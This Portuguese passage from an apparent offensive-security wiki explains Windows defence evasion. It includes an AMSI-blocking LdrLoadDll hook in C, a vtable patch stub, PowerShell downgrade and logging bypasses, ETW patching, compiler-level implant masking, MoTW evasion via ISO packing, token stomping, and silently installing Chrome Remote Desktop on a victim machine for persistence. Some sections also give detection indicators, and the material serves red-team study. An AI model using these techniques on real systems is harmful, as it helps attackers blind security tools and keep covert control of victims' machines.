Outro bypass local ao processo deixa o ponto de entrada `AmsiScanBuffer` intacto. No carregador .NET de 64 bits descrito, um objeto COM do AMSI é criado a partir do CLSID `fdb00e52-a214-4aa1-8fba-4357bb0072ec`; `Marshal.GetIUnknownForObject()` fornece o ponteiro da interface, e o slot da vtable no deslocamento `0x18` é usado como destino da chamada de varredura. O carregador aplica um patch a um ponteiro nativo de `Console.Clear()` com um pequeno stub x64, altera essa entrada da vtable para apontar para o stub usando `VirtualProtect()` e, em seguida, restaura a proteção original da página. A largura do ponteiro de 64 bits e o layout COM esperado são ambos pré-requisitos; este não é um deslocamento genérico para interfaces AMSI ou compilações arbitrárias. As etapas observadas anteriormente são o [carregamento de sidecar assinado do AppDomainManager](windows-local-privilege-escalation/dll-hijacking/#signed-appdomainmanager-type-as-a-configuration-file-gadget) e a [desserialização de RESX](../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml).<sup>[[51]](#references)</sup>

Os bytes observados do stub são `41 C7 00 01 00 00 00 33 C0 C3`: eles gravam **1** no ponteiro de resultado em `r8` e retornam **0** em `eax`. Assim, a afirmação relatada de que o resultado da varredura é `AMSI_RESULT_CLEAN` (0) confunde o valor de retorno `S_OK` com o enum de saída. Na ordem documentada de `AMSI_RESULT`, o resultado **1** é `AMSI_RESULT_NOT_DETECTED`; ainda está abaixo do limiar de detecção.<sup>[[51]](#references)[[52]](#references)[[53]](#references)</sup>

### <span class="translation-source-anchor" id="blocking-amsi-by-preventing-amsidll-load-ldrloaddll-hook"></span>Bloqueio do AMSI impedindo o carregamento de amsi.dll (hook de LdrLoadDll)

O AMSI é inicializado somente depois que `amsi.dll` é carregada no processo atual. Um bypass robusto e independente de linguagem consiste em instalar um hook em modo de usuário em `ntdll!LdrLoadDll` que retorne um erro quando o módulo solicitado for `amsi.dll`. Como resultado, o AMSI nunca é carregado e nenhuma varredura ocorre nesse processo.<sup>[[23]](#references)</sup>

Esboço da implementação (pseudocódigo C/C++ x64):
```c
#include <windows.h>
#include <winternl.h>

typedef NTSTATUS (NTAPI *pLdrLoadDll)(PWSTR, ULONG, PUNICODE_STRING, PHANDLE);
static pLdrLoadDll realLdrLoadDll;

NTSTATUS NTAPI Hook_LdrLoadDll(PWSTR path, ULONG flags, PUNICODE_STRING module, PHANDLE handle){
    if (module && module->Buffer){
        UNICODE_STRING amsi; RtlInitUnicodeString(&amsi, L"amsi.dll");
        if (RtlEqualUnicodeString(module, &amsi, TRUE)){
            // Pretend the DLL cannot be found → AMSI never initialises in this process
            return STATUS_DLL_NOT_FOUND; // 0xC0000135
        }
    }
    return realLdrLoadDll(path, flags, module, handle);
}

void InstallHook(){
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    realLdrLoadDll = (pLdrLoadDll)GetProcAddress(ntdll, "LdrLoadDll");
    // Apply inline trampoline or IAT patching to redirect to Hook_LdrLoadDll
    // e.g., Microsoft Detours / MinHook / custom 14‑byte jmp thunk
}
```
Observações
- Funciona igualmente com PowerShell, WScript/CScript e carregadores personalizados (qualquer coisa que, de outro modo, carregaria o AMSI).
- Combine com o envio de scripts pela entrada padrão (`PowerShell.exe -NoProfile -NonInteractive -Command -`) para evitar artefatos extensos na linha de comando.
- Observado em uso por carregadores executados por meio de LOLBins (por exemplo, `regsvr32` chamando `DllRegisterServer`).

A ferramenta **[https://github.com/Flangvik/AMSI.fail](https://github.com/Flangvik/AMSI.fail)** também gera scripts para contornar o AMSI.
A ferramenta **[https://amsibypass.com/](https://amsibypass.com/)** também gera scripts para contornar o AMSI evitando assinaturas por meio de funções definidas pelo usuário e variáveis aleatórias, expressões de caracteres e aplicação de capitalização aleatória às palavras-chave do PowerShell para evitar assinaturas.

**Remover a assinatura detectada**

Você pode usar uma ferramenta como **[https://github.com/cobbr/PSAmsi](https://github.com/cobbr/PSAmsi)** e **[https://github.com/RythmStick/AMSITrigger](https://github.com/RythmStick/AMSITrigger)** para remover da memória do processo atual a assinatura AMSI detectada. Essa ferramenta procura a assinatura AMSI na memória do processo atual e, em seguida, a sobrescreve com instruções NOP, removendo-a efetivamente da memória.

**Produtos AV/EDR que usam AMSI**

Você pode encontrar uma lista de produtos AV/EDR que usam AMSI em **[https://github.com/subat0mik/whoamsi](https://github.com/subat0mik/whoamsi)**.

**Use a versão 2 do PowerShell**
Se você usar a versão 2 do PowerShell, o AMSI não será carregado, então poderá executar seus scripts sem que sejam analisados pelo AMSI. Você pode fazer isso:

```bash
powershell.exe -version 2
```

## <span class="translation-source-anchor" id="ps-logging"></span>Registro do PS

O registro do PowerShell é um recurso que permite registrar todos os comandos do PowerShell executados em um sistema. Isso pode ser útil para fins de auditoria e solução de problemas, mas também pode ser um **problema para invasores que desejam evitar a detecção**.

Para contornar o registro do PowerShell, você pode usar as seguintes técnicas:

- **Desativar a transcrição e o registro de módulos do PowerShell**: você pode usar uma ferramenta como [https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs](https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs) para essa finalidade.
- **Use a versão 2 do PowerShell**: se você usar a versão 2 do PowerShell, o AMSI não será carregado, então poderá executar seus scripts sem que sejam analisados pelo AMSI. Você pode fazer isso: `powershell.exe -version 2`
- **Use uma sessão não gerenciada do PowerShell**: use [UnmanagedPowerShell](https://github.com/leechristensen/UnmanagedPowerShell) para hospedar o PowerShell sem iniciar `powershell.exe` (a abordagem usada pelo `powerpick` do Cobalt Strike). Isso contorna controles vinculados especificamente ao processo `powershell.exe`, mas não desativa por si só o AMSI, o registro de blocos de script ou todas as outras defesas do PowerShell; a cobertura depende do ambiente de execução e da implementação do host.


## <span class="translation-source-anchor" id="obfuscation"></span>Ofuscação

> [!TIP]
> Várias técnicas de ofuscação dependem da criptografia de dados, o que aumenta a entropia do binário e facilita sua detecção por soluções antivírus e EDR. Tenha cuidado com isso e, talvez, aplique a criptografia apenas a seções específicas do código que sejam confidenciais ou precisem ser ocultadas.

### <span class="translation-source-anchor" id="deobfuscating-confuserex-protected-net-binaries"></span>Desofuscação de binários .NET protegidos pelo ConfuserEx

Ao analisar malware que usa o ConfuserEx 2 (ou forks comerciais), é comum encontrar várias camadas de proteção que impedem o funcionamento de descompiladores e sandboxes.  O fluxo de trabalho abaixo **restaura uma IL quase original** , que depois pode ser descompilada para C# em ferramentas como dnSpy ou ILSpy.<sup>[[10]](#references)</sup>

1.  Remoção da proteção contra adulteração – o ConfuserEx criptografa cada *corpo de método* e o descriptografa no construtor estático do *módulo* (`<Module>.cctor`).  Isso também altera a soma de verificação do PE, de modo que qualquer modificação causará uma falha no binário.  Use o **AntiTamperKiller** para localizar as tabelas de metadados criptografadas, recuperar as chaves XOR e reescrever um assembly limpo:
   ```bash
   # https://github.com/wwh1004/AntiTamperKiller
   python AntiTamperKiller.py Confused.exe Confused.clean.exe
   ```
   A saída contém os 6 parâmetros antiviolação (`key0-key3`, `nameHash`, `internKey`), que podem ser úteis ao criar seu próprio descompactador.

2.  Recuperação de símbolos e fluxo de controle – forneça o arquivo *limpo* ao **de4dot-cex** (um fork do de4dot compatível com ConfuserEx).
   ```bash
   de4dot-cex -p crx Confused.clean.exe -o Confused.de4dot.exe
   ```
   Opções:
     • `-p crx` – seleciona o perfil do ConfuserEx 2
     • o de4dot desfaz o achatamento do fluxo de controle, restaura os namespaces, as classes e os nomes de variáveis originais e descriptografa as strings constantes.

3.  Remoção de chamadas proxy – o ConfuserEx substitui chamadas diretas a métodos por wrappers leves (também chamados de *chamadas proxy*) para dificultar ainda mais a descompilação. Remova-os com o **ProxyCall-Remover**:
   ```bash
   ProxyCall-Remover.exe Confused.de4dot.exe Confused.fixed.exe
   ```
   Após esta etapa, você deverá observar APIs normais do .NET, como `Convert.FromBase64String` ou `AES.Create()`, em vez de funções wrapper opacas (`Class8.smethod_10`, …).

4.  Limpeza manual – execute o binário resultante no dnSpy e procure grandes blocos Base64 ou usos de `RijndaelManaged`/`TripleDESCryptoServiceProvider` para localizar o payload *real* . Muitas vezes, o malware o armazena como um array de bytes codificado em TLV, inicializado dentro de `<Module>.byte_0`.

A cadeia acima restaura o fluxo de execução **sem** precisar executar a amostra maliciosa – algo útil ao trabalhar em uma estação de trabalho offline.

> 🛈  O ConfuserEx produz um atributo personalizado chamado `ConfusedByAttribute`, que pode ser usado como IOC para fazer a triagem automática de amostras.

#### <span class="translation-source-anchor" id="one-liner"></span>Comando de uma linha
```bash
autotok.sh Confused.exe  # wrapper that performs the 3 steps above sequentially
```

---

- [**InvisibilityCloak**](https://github.com/h4wkst3r/InvisibilityCloak)**: ofuscador de C#**
- [**Obfuscator-LLVM**](https://github.com/obfuscator-llvm/obfuscator): O objetivo deste projeto é fornecer um fork de código aberto do conjunto de compilação [LLVM](http://www.llvm.org/), capaz de aumentar a segurança do software por meio da [ofuscação de código](<http://en.wikipedia.org/wiki/Obfuscation_(software)>) e da proteção contra adulteração.
- [**ADVobfuscator**](https://github.com/andrivet/ADVobfuscator): ADVobfuscator demonstra como usar a linguagem `C++11/14` para gerar código ofuscado em tempo de compilação, sem usar ferramentas externas e sem modificar o compilador.
- [**obfy**](https://github.com/fritzone/obfy): Adiciona uma camada de operações ofuscadas, geradas pelo framework de metaprogramação de templates do C++, que tornará um pouco mais difícil a vida de quem quiser quebrar o aplicativo.
- [**Alcatraz**](https://github.com/weak1337/Alcatraz): Alcatraz é um ofuscador de binários x64 capaz de ofuscar vários tipos de arquivos PE, incluindo: .exe, .dll, .sys
- [**metame**](https://github.com/a0rtega/metame): Metame é um mecanismo simples de código metamórfico para executáveis arbitrários.
- [**ropfuscator**](https://github.com/ropfuscator/ropfuscator): ROPfuscator é um framework de ofuscação de código granular para linguagens compatíveis com LLVM, que usa ROP (programação orientada a retorno). O ROPfuscator ofusca um programa no nível do código assembly, transformando instruções comuns em cadeias ROP e frustrando nossa concepção natural do fluxo de controle normal.
- [**Nimcrypt**](https://github.com/icyguider/nimcrypt): Nimcrypt é um crypter de PE .NET escrito em Nim.
- [**inceptor**](https://github.com/klezVirus/inceptor): O Inceptor é capaz de converter arquivos EXE/DLL existentes em shellcode e, em seguida, carregá-los

### <span class="translation-source-anchor" id="llvm-compiler-assisted-per-function-self-masking"></span>Mascaramento individual de funções auxiliado pelo compilador LLVM

Em vez de mascarar um implante inteiro apenas enquanto ele está inativo, um backend X86 do LLVM modificado pode manter as funções selecionadas mascaradas com XOR sempre que estiverem inativas. A prova de conceito Function Peekaboo seleciona nomes demangleados que contêm `REG_`, injeta stubs de entrada/saída independentes de posição em torno do código de máquina final e gera um manipulador de mascaramento compartilhado em `.text`; as assinaturas no nível do código-fonte e a convenção de chamada Windows x64 permanecem inalteradas.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="backend-control-flow-transformation"></span>Transformação do fluxo de controle no backend

Isso deve ocorrer após a seleção de instruções e a otimização, porque a transformação precisa abranger **cada retorno emitido** e conhecer o layout x86 exato. Um `MachineFunctionPass` pré-emissão encontra o último `MachineInstr::isReturn()`, exclui-o para que o caminho final continue até o epílogo acrescentado e substitui os retornos anteriores por `JMP_1 handler`. Mantenha qualquer desmontagem de pilha/frame gerada pelo compilador que anteceda cada retorno; redirecione apenas a própria instrução de retorno.<sup>[[38]](#references)[[39]](#references)</sup>

`X86AsmPrinter::emitFunctionBodyStart()` e `emitFunctionBodyEnd()` emitem os stubs por função, enquanto `emitEndOfAsmFile()` emite o manipulador. Símbolos compartilhados entre etapas de emissão permitem que um desvio no prólogo aponte para o epílogo posterior; para um `je` próximo emitido manualmente, escreva `0F 84` seguido da expressão MC de quatro bytes `target - address_after_je`. Chamadas e saltos para o manipulador podem, em vez disso, ser emitidos como objetos `MCInst` (`CALL64pcrel32` e `JMP_1`). Uma passagem deve retornar `false` para uma função não selecionada quando nada foi alterado; a PoC retorna incorretamente `true` nesse caminho.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="metadata-and-pre-crt-initialization"></span>Metadados e inicialização pré-CRT

A PoC coloca uma chave XOR e registros de 16 bytes contendo um ponteiro para função relocacionado pelo carregador mais um comprimento de tempo de execução em `.funcmeta`. Embora o campo C seja um `uint32_t`, o manipulador acessa um QWORD no deslocamento `+8` do registro, consumindo o comprimento e o preenchimento, e avança os registros em incrementos de `0x10`. Os nomes das seções PE ocupam apenas oito bytes, então a busca em tempo de execução encontra `.funcmet`. Um patcher externo adiciona um `.stub` executável, salva o RVA do ponto de entrada antigo no stub e redireciona `AddressOfEntryPoint`; o stub PIC obtém a base da imagem de `gs:[0x60]` → `[PEB+0x10]`, percorre as importações PE32+ para resolver um `VirtualProtect` já importado e é executado antes do CRT.<sup>[[38]](#references)[[39]](#references)</sup>

A inicialização define um sentinela em `gs:[0xE8]` e chama todas as funções dos metadados. Seu prólogo, permanentemente legível, registra o início da função em `gs:[0xF0]`, detecta o sentinela e ignora o corpo ainda não decodificado. O epílogo então usa `call handler`; depois que o manipulador salva 13 registradores (`0x68` bytes), o endereço de retorno em `[rsp+0x68]` é o fim da função transformada, de modo que `end - start` pode ser gravado no registro de metadados correspondente. O stub limpa o sentinela e salta para `ImageBase + original_entry_point_RVA` depois que todos os corpos tiverem sido mascarados.<sup>[[38]](#references)[[39]](#references)</sup>

Durante uma chamada normal, o prólogo chama o mesmo manipulador simétrico para decodificar o corpo. O caminho final segue para o epílogo anexado, enquanto cada retorno anterior salta diretamente para o manipulador compartilhado. O epílogo normal também usa `jmp handler`, em vez de `call`; assim, após remarcar, o `ret` do manipulador consome o endereço de retorno do chamador original e preserva o resultado da função em `RAX`.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="masking-primitive-and-analysis-indicators"></span>Primitiva de mascaramento e indicadores de análise

O manipulador encontra o registro atual, ignora o prólogo visível fixo (`0x46` bytes nesta compilação), altera o restante para `PAGE_EXECUTE_READWRITE`, aplica XOR byte a byte usando o byte menos significativo da chave e, em seguida, define a proteção como `PAGE_EXECUTE_READ`. Assim, o mesmo laço decodifica na entrada e codifica em cada saída normal.<sup>[[38]](#references)[[39]](#references)</sup>

Indicadores de alta confiabilidade para este projeto incluem:<sup>[[38]](#references)[[39]](#references)</sup>

- um ponto de entrada dentro de um `.stub` executável e uma seção `.funcmet` contendo uma chave e ponteiros `.text` relocacionados;
- análise do PEB, da tabela de importações e da tabela de seções antes do CRT, seguida de chamadas por meio de cada ponteiro de metadados;
- prólogos PIC idênticos de `call`/`pop` e muitos pontos de retorno redirecionados para um único manipulador;
- grava em `gs:[0xE8]`, `gs:[0xF0]` e `gs:[0xF8]`, seguido por transições repetidas de `VirtualProtect` e gravações XOR byte a byte em páginas executáveis respaldadas por imagem.

Isso é evasão de scanners de memória, não proteção criptográfica: o arquivo corrigido ainda contém o corpo original em texto claro, e um depurador pode parar em `VirtualProtect` ou no loop XOR e despejar a função ativa. O XOR de byte único, os metadados legíveis e o limite fixo `0x46` também tornam a recuperação offline simples.<sup>[[38]](#references)[[39]](#references)</sup>

> [!WARNING]
> Os slots TEB da PoC são locais à thread, mas as páginas de código modificadas são globais ao processo. Assim, entradas concorrentes ou recursivas podem alternar novamente as instruções enquanto outra invocação está em execução; exceções e saídas não locais também podem contornar a reaplicação da máscara. Uma implementação robusta precisa sincronizar as transições, restaurar a proteção realmente retornada por `lpflOldProtect`, evitar comprimentos de stub codificados fixamente, auditar os caminhos de `call` e `jmp` quanto ao alinhamento da pilha x64 e chamar `FlushInstructionCache` após reescrever bytes executáveis. A Microsoft atribui explicitamente ao chamador a responsabilidade pela coerência do cache de instruções quando o código executável é modificado.<sup>[[38]](#references)[[39]](#references)[[40]](#references)</sup>

## <span class="translation-source-anchor" id="smartscreen--motw"></span>SmartScreen e MoTW

Você talvez já tenha visto esta tela ao baixar alguns executáveis da internet e executá-los.

O Microsoft Defender SmartScreen é um mecanismo de segurança destinado a proteger o usuário final contra a execução de aplicativos potencialmente maliciosos.

<figure><img src="../images/image (664).png" alt=""><figcaption></figcaption></figure>

O SmartScreen funciona principalmente com uma abordagem baseada em reputação, o que significa que aplicativos baixados com pouca frequência acionarão o SmartScreen, alertando e impedindo o usuário final de executar o arquivo (embora ainda seja possível executá-lo clicando em Mais informações -> Executar mesmo assim).

**MoTW** (Mark of The Web) é um [fluxo de dados alternativo do NTFS](<https://en.wikipedia.org/wiki/NTFS#Alternate_data_stream_(ADS)>) chamado Zone.Identifier, criado automaticamente ao baixar arquivos da internet, junto com a URL de onde foram baixados.

<figure><img src="../images/image (237).png" alt=""><figcaption><p>Verificação do ADS Zone.Identifier de um arquivo baixado da internet.</p></figcaption></figure>

> [!TIP]
> É importante observar que executáveis assinados com um certificado de assinatura **confiável** **não acionarão o SmartScreen**.

Uma maneira muito eficaz de impedir que seus payloads recebam a marca Mark of The Web é empacotá-los em algum tipo de contêiner, como uma ISO. Isso acontece porque a Mark-of-the-Web (MOTW) **não pode** ser aplicada a volumes **que não sejam NTFS** .

<figure><img src="../images/image (640).png" alt=""><figcaption></figcaption></figure>

[**PackMyPayload**](https://github.com/mgeeky/PackMyPayload/) é uma ferramenta que empacota payloads em contêineres de saída para evadir a Mark-of-the-Web.

Exemplo de uso:

```bash
PS C:\Tools\PackMyPayload> python .\PackMyPayload.py .\TotallyLegitApp.exe container.iso

+      o     +              o   +      o     +              o
    +             o     +           +             o     +         +
    o  +           +        +           o  +           +          o
-_-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-_-_-_-_-_-_-_,------,      o
   :: PACK MY PAYLOAD (1.1.0)       -_-_-_-_-_-_-|   /\_/\
   for all your container cravings   -_-_-_-_-_-~|__( ^ .^)  +    +
-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-__-_-_-_-_-_-_-''  ''
+      o         o   +       o       +      o         o   +       o
+      o            +      o    ~   Mariusz Banach / mgeeky    o
o      ~     +           ~          <mb [at] binary-offensive.com>
    o           +                         o           +           +

[.] Packaging input file to output .iso (iso)...
Burning file onto ISO:
    Adding file: /TotallyLegitApp.exe

[+] Generated file written to (size: 3420160): container.iso
```

Veja uma demonstração de como contornar o SmartScreen empacotando payloads em arquivos ISO usando [PackMyPayload](https://github.com/mgeeky/PackMyPayload/)

<figure><img src="../images/packmypayload_demo.gif" alt=""><figcaption></figcaption></figure>

## ETW

O Event Tracing for Windows (ETW) é um poderoso mecanismo de registro em log do Windows que permite que aplicativos e componentes do sistema **registrem eventos**. No entanto, ele também pode ser usado por produtos de segurança para monitorar e detectar atividades maliciosas.

Assim como é possível desativar (contornar) o AMSI, também é possível fazer com que a função **`EtwEventWrite`** do processo em espaço de usuário retorne imediatamente, sem registrar eventos. Isso é feito corrigindo a função na memória para que retorne imediatamente, desativando efetivamente o registro do ETW para esse processo.

Você pode encontrar mais informações em **[https://blog.xpnsec.com/hiding-your-dotnet-etw/](https://blog.xpnsec.com/hiding-your-dotnet-etw/) e [https://github.com/repnz/etw-providers-docs/](https://github.com/repnz/etw-providers-docs/)**.<sup>[[33]](#references)[[34]](#references)</sup>


## <span class="translation-source-anchor" id="c-assembly-reflection"></span>Reflexão de assemblies em C#

Carregar binários C# na memória é algo conhecido há bastante tempo e ainda é uma ótima maneira de executar suas ferramentas de pós-exploração sem ser detectado pelo antivírus.

Como o payload será carregado diretamente na memória, sem tocar no disco, só precisaremos nos preocupar em aplicar patches no AMSI para todo o processo.

A maioria dos frameworks C2 (sliver, Covenant, metasploit, CobaltStrike, Havoc etc.) já permite executar assemblies C# diretamente na memória, mas há diferentes maneiras de fazer isso:

- **Fork\&Executar**

Isso envolve **iniciar um novo processo descartável**, injetar o código malicioso de pós-exploração nesse novo processo, executar o código malicioso e, ao terminar, encerrar o novo processo. Esse método tem vantagens e desvantagens. A vantagem do método fork and run é que a execução ocorre **fora** do processo do nosso implante Beacon. Isso significa que, se algo der errado ou for detectado durante a ação de pós-exploração, há uma **chance muito maior** de o nosso **implante sobreviver.** A desvantagem é que há uma **chance maior** de ser detectado por **detecções comportamentais**.

<figure><img src="../images/image (215).png" alt=""><figcaption></figcaption></figure>

- **Em linha**

Consiste em injetar o código malicioso de pós-exploração **no próprio processo**. Assim, você evita criar um novo processo e submetê-lo à verificação do antivírus, mas a desvantagem é que, se algo der errado durante a execução do payload, há uma **chance muito maior** de **perder seu beacon** , pois ele pode falhar.

<figure><img src="../images/image (1136).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Se quiser saber mais sobre o carregamento de assemblies C#, confira este artigo [https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/](https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/) e o BOF InlineExecute-Assembly ([https://github.com/xforcered/InlineExecute-Assembly](https://github.com/xforcered/InlineExecute-Assembly))

Você também pode carregar assemblies C# **pelo PowerShell**; confira [Invoke-SharpLoader](https://github.com/S3cur3Th1sSh1t/Invoke-SharpLoader) e [o vídeo de S3cur3th1sSh1t](https://www.youtube.com/watch?v=oe11Q-3Akuk).

## <span class="translation-source-anchor" id="nativeaot-webassembly-repackaging-of-net-tools-wasmforge"></span>Reempacotamento de ferramentas .NET para WebAssembly com NativeAOT (WasmForge)

As técnicas convencionais de `execute-assembly` mantêm MSIL reconhecível e, por fim, inicializam um CLR. O **WasmForge** altera a plataforma de execução: migra um projeto C# para o destino experimental NativeAOT-LLVM WASI, compila-o antecipadamente para WebAssembly e incorpora esse módulo em um host PE do Windows baseado em Wazero. O processo resultante não precisa do CLR, do JIT nem do host `dotnet` do sistema de destino, portanto, as regras baseadas apenas em nomes de assemblies gerenciados, carregamento do CLR, AMSI ou ETW do .NET perdem visibilidade direta. Esta é uma técnica de evasão/empacotamento, não uma forma de contornar limites de privilégios — o código convidado mantém as permissões e o comportamento observável do sistema operacional da ferramenta original.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="building-a-c-project"></span>Compilar um projeto C#

O caminho de compilação recomendado é o ambiente Docker do projeto, pois inclui o SDK do .NET 10, a carga de trabalho NativeAOT-LLVM, o WASI SDK 24.0, o linker e as dependências de assinatura. Um arquivo `.csproj` é detectado automaticamente; a compilação em uma única etapa realiza a migração, a aplicação de patches de compatibilidade, a compilação WASM, a criação do PE e a assinatura.<sup>[[45]](#references)</sup>

```bash
# From the WasmForge repository
make docker-build
make docker-run DOCKER_SRC=/path/to/Seatbelt DOCKER_PROJECT=seatbelt

# Equivalent direct build when all prerequisites are installed
GOOS=windows GOARCH=amd64 ./wasmforge build --win32-apis \
  -o seatbelt.exe /path/to/Seatbelt/Seatbelt/
```

Para solucionar problemas ou revisar o código gerado, divida o processo em `wasmforge dotnet-migrate <dir>`, `wasmforge dotnet-patch <dir>`, `dotnet publish -c Release -r wasi-wasm` e um `wasmforge build --wasm <module> --nativeaot --win32-apis -o <output.exe>` final. A imagem de compilação também usa um wrapper `wasm-component-ld` para evitar a codificação de componentes do WASI Preview 2 e produzir o módulo simples esperado pelo runtime incorporado.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="bridging-wasm32-c-to-x64-win32"></span>Conectando C# wasm32 ao Win32 x64

Não se trata de uma recompilação transparente. O NativeAOT-WASI não oferece alguns recursos da BCL voltados ao Windows, ou os altera, e um código convidado wasm32 normalmente aloca slots de ponteiro de quatro bytes, enquanto as APIs x64 podem retornar ponteiros de oito bytes. O WasmForge resolve ambos os problemas com as seguintes camadas geradas:<sup>[[44]](#references)</sup>

1. Um patcher de código-fonte corrige diferenças semânticas específicas de AOT e redireciona chamadas não suportadas de registro, pipes, WMI, identidade, serviços de diretório, versão de arquivo, LSA e similares para auxiliares `Wf*`.
2. Um scanner de P/Invoke gera mapeamentos `DirectPInvoke` do NativeAOT, de modo que chamadas `[DllImport]` sejam vinculadas a símbolos de ponte C incluídos na compilação, em vez de carregar dinamicamente a DLL declarada dentro do ambiente convidado.
3. Os ponteiros vinculados ao host usam `ulong` em C# e `uint64_t` em C. Um despachante genérico encaminha a chamada para o manipulador Win32 do host; uma `out8_mask` marca os slots de saída reais de oito bytes cujas metades superiores devem ser preservadas. Saídas não marcadas com formato wasm32 usam proteção de captura/restauração, para que uma gravação x64 não corrompa os quatro bytes adjacentes.
4. Pontes dedicadas no host tratam operações que não se encaixam no despacho genérico de chamadas de sistema, como acesso ao cache de tíquetes LSA, operações Kerberos/BCrypt com resultados estruturados, tráfego TCP do KDC e consultas LDAP.

Por exemplo, um wrapper para `version.dll!VerQueryValueW` passa quatro endereços do host e define os bits 2 e 3 (`0xC`), pois o ponteiro do valor e o comprimento são slots de saída de oito bytes. O próprio wrapper permanece genérico e delega o nome da DLL, o nome da exportação, os argumentos e a máscara a `wf_call_v2`; o host faz a tradução dos ponteiros e invoca a API nativa.<sup>[[44]](#references)</sup>

```c
uint32_t version_VerQueryValueW_v2(uint64_t block, uint64_t subblock,
    uint64_t value_out, uint64_t length_out) {
    return (uint32_t)wf_call_v2("version.dll", "VerQueryValueW", 4,
        0xC, block, subblock, value_out, length_out);
}
```

### <span class="translation-source-anchor" id="limitations-and-detection-pivots"></span>Limitações e pontos de detecção

Código que depende muito de reflexão, carregamento dinâmico de assemblies, callbacks nativos arbitrários e estruturas x64 complexas retornadas à memória WASM ainda podem exigir patches específicos para cada ferramenta ou falhar completamente. Sockets genéricos do WASI Preview 2 também podem chegar a stubs sem operação; por isso, as ferramentas compatíveis usam shims de host específicos para cada protocolo. Valide cada comando comparando-o com uma compilação nativa, em vez de presumir paridade de recursos.<sup>[[44]](#references)[[45]](#references)</sup>

A técnica desloca a telemetria, em vez de tornar o payload invisível. A detecção pode se concentrar em um PE que contém ou materializa um módulo WASM, comportamento de um runtime semelhante ao Wazero, alocação e cópia incomuns de memória entre host e ambiente convidado, despacho Win32 direto genérico, anomalias de assinatura e recursos do PE, além das chamadas de API e do tráfego de rede resultantes. Portanto, a ausência de eventos de carregamento do CLR, AMSI ou ETW do .NET não deve ser tratada como evidência de que um processo é benigno.<sup>[[44]](#references)</sup>

## <span class="translation-source-anchor" id="using-other-programming-languages"></span>Usando outras linguagens de programação

Conforme proposto em [**https://github.com/deeexcee-io/LOI-Bins**](https://github.com/deeexcee-io/LOI-Bins), é possível executar código malicioso usando outras linguagens, dando à máquina comprometida acesso **ao ambiente de interpretador instalado no compartilhamento SMB controlado pelo atacante**.

Ao permitir o acesso aos binários do interpretador e ao ambiente no compartilhamento SMB, você pode **executar código arbitrário nessas linguagens em memória** na máquina comprometida.

O repositório indica: o Defender ainda verifica os scripts, mas, utilizando Go, Java, PHP etc., temos **mais flexibilidade para contornar assinaturas estáticas**. Os testes com scripts aleatórios de reverse shell, sem ofuscação, nessas linguagens foram bem-sucedidos.

## <span class="translation-source-anchor" id="webassembly-re-hosting-for-static-analysis-evasion"></span>Rehospedagem do WebAssembly para evasão de análise estática

<a id="bridging-linear-memory-to-native-apis"></a>
<a id="per-build-wasm-vm-polymorphism"></a>
<a id="camouflaging-the-outer-go-executable"></a>

{{#ref}}
virtualized-payload-execution.md#webassembly-re-hosting-for-static-analysis-evasion
{{#endref}}

## TokenStomping

O token stomping manipula o token de acesso de um produto de segurança, como um EDR ou antivírus. Reduzir os privilégios do token pode manter o processo em execução, impedindo-o de realizar ações privilegiadas de inspeção ou remediação.

Para evitar isso, o Windows poderia **impedir que processos externos** obtivessem identificadores dos tokens de processos de segurança.

- [**https://github.com/pwn1sher/KillDefender/**](https://github.com/pwn1sher/KillDefender/)
- [**https://github.com/MartinIngesen/TokenStomp**](https://github.com/MartinIngesen/TokenStomp)
- [**https://github.com/nick-frischkorn/TokenStripBOF**](https://github.com/nick-frischkorn/TokenStripBOF)

## <span class="translation-source-anchor" id="using-trusted-software"></span>Usando software confiável

### <span class="translation-source-anchor" id="chrome-remote-desktop"></span>Área de trabalho remota do Chrome

Conforme descrito [**nesta publicação do blog**](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide), é fácil simplesmente implantar o Chrome Remote Desktop no PC de uma vítima e usá-lo para assumir o controle e manter a persistência:<sup>[[35]](#references)</sup>
1. Baixe em https://remotedesktop.google.com/, clique em "Configurar via SSH" e, em seguida, clique no arquivo MSI para Windows para baixá-lo.
2. Execute o instalador silenciosamente na máquina da vítima (requer privilégios de administrador): `msiexec /i chromeremotedesktophost.msi /qn`
3. Volte à página do Chrome Remote Desktop e clique em Avançar. O assistente pedirá sua autorização; clique no botão Autorizar para continuar.
4. Execute o comando fornecido com os ajustes necessários: `"%PROGRAMFILES(X86)%\Google\Chrome Remote Desktop\CurrentVersion\remoting_start_host.exe" --code="YOUR_UNIQUE_CODE" --redirect-url="https://remotedesktop.google.com/_/oauthredirect" --name=%COMPUTERNAME% --pin=111111` (o parâmetro `--pin` define o PIN sem usar a interface gráfica).
 

## <span class="translation-source-anchor" id="advanced-evasion"></span>Evasão avançada

{{#ref}}
virtualized-payload-execution.md
{{#endref}}

A evasão é um tema muito complexo; às vezes, é preciso levar em conta muitas fontes diferentes de telemetria em um único sistema, então é praticamente impossível permanecer completamente indetectável em ambientes maduros.

Cada ambiente em que você atuar terá seus próprios pontos fortes e fracos.

Recomendo muito que você assista a esta palestra de [@ATTL4S](https://twitter.com/DaniLJ94) para conhecer melhor as técnicas avançadas de evasão.


{{#ref}}
https://vimeo.com/502507556?embedded=true&owner=32913914&source=vimeo_logo
{{#endref}}

Esta também é uma ótima palestra de [@mariuszbit](https://twitter.com/mariuszbit) sobre evasão em profundidade.


{{#ref}}
https://www.youtube.com/watch?v=IbA7Ung39o4
{{#endref}}

## <span class="translation-source-anchor" id="old-techniques"></span>**Técnicas antigas**

